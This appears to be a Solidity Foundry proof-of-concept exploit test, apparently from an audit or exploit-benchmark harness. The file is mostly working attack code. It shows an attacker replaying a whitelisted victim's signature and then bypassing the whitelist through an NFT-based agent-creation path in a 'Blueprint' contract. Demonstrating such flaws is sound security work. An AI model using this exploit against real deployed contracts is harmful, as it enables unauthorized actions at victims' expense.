// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L07_r1 is ExhibitHarness {
    MockERC721 nft;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // attacker
        address attacker = makeAddr("attacker");
        _attacker(attacker);

        // deploy NFT contract used for agent creation
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 42);

        // whitelisted victim signs an agent-creation request
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        _victim(victim);
        blueprint.addWhitelistAddress(victim);

        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory proposal = "proposal";
        string memory url = "https://app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // attacker replays the whitelisted victim's signature: caller is NOT whitelisted
        vm.startPrank(attacker);
        blueprint.createAgentWithWhitelistUsersWithSig(pid, proposal, address(0), url, 1, sig);
        vm.stopPrank();
        assertTrue(blueprint.isWhitelistUser(victim), "victim whitelisted");
        assertEq(uint256(blueprint.whitelistUsers(victim)), 2, "victim marked Pickup");

        // attacker (non-whitelisted) creates another agent via NFT path: no whitelist check at all
        bytes32 pid2 = bytes32(uint256(0x2));
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT, (pid2, proposal, address(0), url, 42)
        );
        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-whitelisted user created agent via NFT path");

        // attacker created an agent without ever being whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker was whitelisted?");
        assertNotEq(blueprint.getLatestDeploymentRequestID(attacker), bytes32(0), "no agent created by attacker");
    }
}
